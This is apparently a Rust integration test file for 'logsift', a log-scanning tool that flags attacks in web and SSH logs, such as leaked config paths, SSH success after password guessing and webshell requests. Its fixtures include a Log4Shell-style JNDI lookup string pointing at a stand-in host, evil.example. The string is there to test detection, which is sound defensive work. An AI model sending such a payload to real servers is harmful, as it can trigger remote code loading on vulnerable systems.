//! The real binary on small log files.

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

fn dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("logsift-cli-{tag}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn run(args: &[&Path]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_logsift"))
        .args(args)
        .output()
        .unwrap()
}

fn out(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).into_owned()
}

fn err(o: &Output) -> String {
    String::from_utf8_lossy(&o.stderr).into_owned()
}

fn web(ip: &str, sec: u32, req: &str, status: u16) -> String {
    format!(
        "{ip} - - [19/Dec/2026:10:{:02}:{:02} +0000] \"{req}\" {status} {} \"-\" \"ua\"\n",
        sec / 60,
        sec % 60,
        // every page its own size, as on a real site, and not just as long as its address
        req.len() * 37
    )
}

fn logs(d: &Path) -> (PathBuf, PathBuf) {
    let mut access = String::new();
    access += &web("198.51.100.8", 1, "GET /.env HTTP/1.1", 200);
    access += &web(
        "198.51.100.9",
        2,
        "GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1",
        400,
    );
    access += &web("198.51.100.7", 3, "GET /index.html HTTP/1.1", 200);
    access += "this line is not a log line\n";
    let mut auth = String::new();
    for i in 0..6 {
        auth += &format!(
            "Dec 19 10:00:{:02} vps sshd[9]: Failed password for invalid user guess{i} from 203.0.113.5 port 22 ssh2\n",
            i * 5
        );
    }
    auth += "Dec 19 10:02:00 vps sshd[9]: Accepted password for lazyfrog from 203.0.113.5 port 22 ssh2\n";
    let (a, b) = (d.join("access.log"), d.join("auth.log"));
    std::fs::write(&a, access).unwrap();
    std::fs::write(&b, auth).unwrap();
    (a, b)
}

#[test]
fn finds_the_problems_exits_1_and_never_prints_attacker_text_or_failed_names() {
    let d = dir("find");
    let (a, b) = logs(&d);
    let o = run(&[&a, &b, Path::new("--year"), Path::new("2026")]);
    let (so, se) = (out(&o), err(&o));
    assert_eq!(o.status.code(), Some(1), "{so}{se}");
    for want in [
        "sensitive-path-served",
        "ssh-success-after-failures",
        "/.env",
        "203.0.113.5",
    ] {
        assert!(so.contains(want), "{want} missing:\n{so}");
    }
    assert!(!so.contains("evil.example") && !so.contains("ldap"), "{so}");
    assert!(
        !so.contains("guess"),
        "failed user names are never shown: {so}"
    );
    assert!(se.contains("1 not understood"), "{se}");
    assert!(se.contains("2 high in 11 lines"), "{se}");
    assert!(
        se.contains("1 guessed SSH logins"),
        "background noise is counted, not listed: {se}"
    );
    let o = run(&[
        &a,
        &b,
        Path::new("--year"),
        Path::new("2026"),
        Path::new("--min-severity"),
        Path::new("low"),
    ]);
    for want in ["ssh-guessing", "exploit-string-attempt", "jndi-lookup"] {
        assert!(out(&o).contains(want), "{want} missing:\n{}", out(&o));
    }
    assert!(!out(&o).contains("ldap"));
}

#[test]
fn baseline_shows_only_what_is_new_and_json_lines_parse() {
    let d = dir("base");
    let (a, b) = logs(&d);
    let bl = d.join("seen.baseline");
    let year = [Path::new("--year"), Path::new("2026")];
    let o = run(&[
        &a,
        &b,
        year[0],
        year[1],
        Path::new("--baseline"),
        &bl,
        Path::new("--save-baseline"),
    ]);
    assert_eq!(o.status.code(), Some(1));
    let o = run(&[&a, &b, year[0], year[1], Path::new("--baseline"), &bl]);
    assert_eq!(o.status.code(), Some(0), "{}{}", out(&o), err(&o));
    assert_eq!(out(&o), "");
    // a new problem shows alone
    let mut text = std::fs::read_to_string(&a).unwrap();
    text += &web(
        "198.51.100.20",
        10,
        "GET /wp-content/uploads/x.php HTTP/1.1",
        200,
    );
    std::fs::write(&a, text).unwrap();
    let o = run(&[
        &a,
        &b,
        year[0],
        year[1],
        Path::new("--baseline"),
        &bl,
        Path::new("--jsonl"),
    ]);
    assert_eq!(o.status.code(), Some(1));
    let lines: Vec<serde_json::Value> = out(&o)
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(lines.len(), 1, "{lines:?}");
    assert_eq!(lines[0]["kind"], "possible-webshell-served");
    assert_eq!(lines[0]["id"].as_str().unwrap().len(), 16);
}

#[test]
fn usage_errors_and_compressed_files() {
    let d = dir("usage");
    let (a, _) = logs(&d);
    let o = run(&[&a, Path::new("--min-severity"), Path::new("loud")]);
    assert_eq!(o.status.code(), Some(2));
    let o = run(&[&d.join("missing.log")]);
    assert_eq!(o.status.code(), Some(2));
    let o = run(&[&a, Path::new("--burst"), Path::new("0")]);
    assert_eq!(o.status.code(), Some(2));
    let o = run(&[&a, Path::new("--since"), Path::new("soon")]);
    assert_eq!(o.status.code(), Some(2));
    // a damaged archive is an error, never an empty and therefore clean log
    let gz = d.join("old.log.gz");
    std::fs::write(&gz, b"\x1f\x8bxxxxxxxxxxxxxxxx").unwrap();
    let o = run(&[&gz]);
    assert_eq!(o.status.code(), Some(2), "{}", err(&o));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn a_log_it_cannot_understand_is_not_called_clean() {
    let d = dir("unknown");
    let f = d.join("strange.log");
    std::fs::write(&f, "some other program wrote this\nand this\n").unwrap();
    let o = run(&[&f]);
    assert_eq!(o.status.code(), Some(2), "{}", err(&o));
    assert!(err(&o).contains("none of the 2 lines"), "{}", err(&o));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn a_folder_of_rotated_logs_is_read_in_time_order() {
    let d = dir("folder");
    // the guessing is in the older file, the login in the newer one, which sorts first by name
    let mut old = String::new();
    for i in 0..6 {
        old += &format!(
            "2026-12-19T09:59:{i:02}+00:00 h sshd[1]: Failed password for x from 203.0.113.5 port {i} ssh2\n"
        );
    }
    std::fs::write(d.join("auth.log.1"), old).unwrap();
    std::fs::write(
        d.join("auth.log"),
        "2026-12-19T10:00:00+00:00 h sshd[1]: Accepted password for bob from 203.0.113.5 port 9 ssh2\n",
    )
    .unwrap();
    let o = run(&[&d]);
    assert_eq!(o.status.code(), Some(1), "{}{}", out(&o), err(&o));
    assert!(out(&o).contains("ssh-success-after-failures"));
    assert!(
        err(&o).contains("2026-12-19 09:59:00 UTC to 2026-12-19 10:00:00 UTC"),
        "{}",
        err(&o)
    );
    std::fs::remove_dir_all(d).unwrap();
}

fn text(args: &[&str]) -> (Option<i32>, String, String) {
    let o = Command::new(env!("CARGO_BIN_EXE_logsift"))
        .args(args)
        .output()
        .unwrap();
    (o.status.code(), out(&o), err(&o))
}

#[test]
fn the_demo_and_the_line_of_a_finding() {
    let (code, so, _) = text(&["--demo"]);
    assert_eq!(code, Some(0), "a demo is no alarm");
    assert!(so.contains("shop.example/.git/"), "{so}");
    assert!(so.contains("demo/access.log line 6"), "{so}");
    assert!(!so.contains("app.example"), "{so}");
    assert!(!so.contains('\x1b'), "no colours in a pipe");
    assert_eq!(text(&[]).0, Some(2));
    assert_eq!(text(&["--demo", "x.log"]).0, Some(2));
}

#[test]
fn everything_one_address_did() {
    let d = dir("about");
    let (a, b) = logs(&d);
    let (a, b) = (a.to_str().unwrap(), b.to_str().unwrap());
    let (code, so, se) = text(&[a, b, "--year", "2026", "--about", "203.0.113.5"]);
    assert_eq!(code, Some(0), "{se}");
    assert!(so.contains("6 refused attempts with 6 different"), "{so}");
    assert!(so.contains("user lazyfrog with password"), "{so}");
    assert!(!so.contains("guess"), "{so}");
    let (_, so, _) = text(&[a, "--about", "::ffff:198.51.100.8"]);
    assert!(so.contains("/.env") && so.contains("line 1"), "{so}");
    assert_eq!(text(&[a, "--about", "somebody"]).0, Some(2));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn the_servers_time_zone_can_be_given() {
    let d = dir("zone");
    let (_, b) = logs(&d);
    let b = b.to_str().unwrap();
    let (_, _, se) = text(&[b, "--year", "2026", "--zone", "+02:00"]);
    assert!(se.contains("2026-12-19 08:00:00 UTC to"), "{se}");
    let (_, _, se) = text(&[b, "--year", "2026", "--zone", "-0500"]);
    assert!(se.contains("2026-12-19 15:00:00 UTC to"), "{se}");
    assert_eq!(text(&[b, "--zone", "Paris"]).0, Some(2));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn what_a_folder_holds_and_cannot_be_read_is_told_and_is_not_clean() {
    let d = dir("unread");
    let site = d.join("nginx");
    std::fs::create_dir_all(&site).unwrap();
    std::fs::write(
        site.join("access.log"),
        web("198.51.100.1", 1, "GET / HTTP/1.1", 200),
    )
    .unwrap();
    std::fs::write(d.join("dpkg.log"), "2026-12-19 10:00:00 status x\n").unwrap();
    let folder = d.to_str().unwrap();
    let (code, _, se) = text(&[folder]);
    assert_eq!(code, Some(0), "{se}");
    assert!(
        se.contains("nothing was judged in: ") && se.contains("dpkg.log"),
        "{se}"
    );
    std::fs::write(d.join("old.log.xz"), b"\xfd7zXZ\x00\x00").unwrap();
    let (code, _, se) = text(&[folder]);
    assert_eq!(code, Some(2), "{se}");
    assert!(se.contains("old.log.xz: it is packed with xz"), "{se}");
    // a finding still beats that
    let leak = web("198.51.100.1", 1, "GET /.env HTTP/1.1", 200)
        + &web("198.51.100.1", 2, "GET /.htpasswd HTTP/1.1", 404);
    std::fs::write(site.join("access.log"), leak).unwrap();
    assert_eq!(text(&[folder]).0, Some(1));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn a_quiet_log_is_clean() {
    let d = dir("clean");
    let f = d.join("a.log");
    std::fs::write(&f, web("198.51.100.1", 1, "GET / HTTP/1.1", 200)).unwrap();
    let o = run(&[&f]);
    assert_eq!(o.status.code(), Some(0));
    assert_eq!(out(&o), "");
}
